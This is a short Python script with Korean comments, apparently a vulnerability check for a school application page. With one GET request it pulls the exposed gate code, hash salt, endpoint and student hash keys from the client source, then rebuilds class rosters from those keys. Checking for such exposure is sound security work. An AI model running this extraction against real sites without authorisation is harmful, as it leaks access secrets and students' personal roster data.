"""
1_dump_secrets.py
브라우저 소스만 보면 누구나 얻는 값 + 명부 구조 추출.
비파괴: GET 1회. 검증 항목 = "클라에 비밀이 다 노출되는가".
실행: python3 1_dump_secrets.py
"""
import json
from collections import defaultdict
from common import fetch, extract_client_data, TARGET

status, headers, html = fetch(TARGET)
d = extract_client_data(html)

print("=" * 60)
print("[즉시 노출되는 비밀값] - 소스 보기만 하면 끝")
print("=" * 60)
print("접속코드(GATE_CODE):", d["gate_code"])
print("솔트(HASH_SALT)    :", d["salt"])
print("엔드포인트          :", d["script_url"])
print("신청 시작/마감      :", d["open"], "~", d["close"])
print("학생 해시 개수      :", len(d["hashes"]))

# 명부 구조 (어느 반 몇 명, 결번)
by_class = defaultdict(list)
for k in d["hashes"]:
    g, c, n = k.split("-")
    by_class[c].append(int(n))

print()
print("=" * 60)
print("[명부 구조] - 해시 키만으로 재구성")
print("=" * 60)
total = 0
for c in sorted(by_class, key=int):
    nums = sorted(by_class[c])
    total += len(nums)
    mx = max(nums)
    missing = [i for i in range(1, mx + 1) if i not in nums]
    miss = f"  결번: {missing}" if missing else ""
    print(f"  {c}반: {len(nums)}명 (1~{mx}){miss}")
print(f"  합계: {total}명")

print()
print("판정: 위 값이 보이면 = 클라에 비밀 노출됨(취약). MISSING이면 = 막힌 것.")
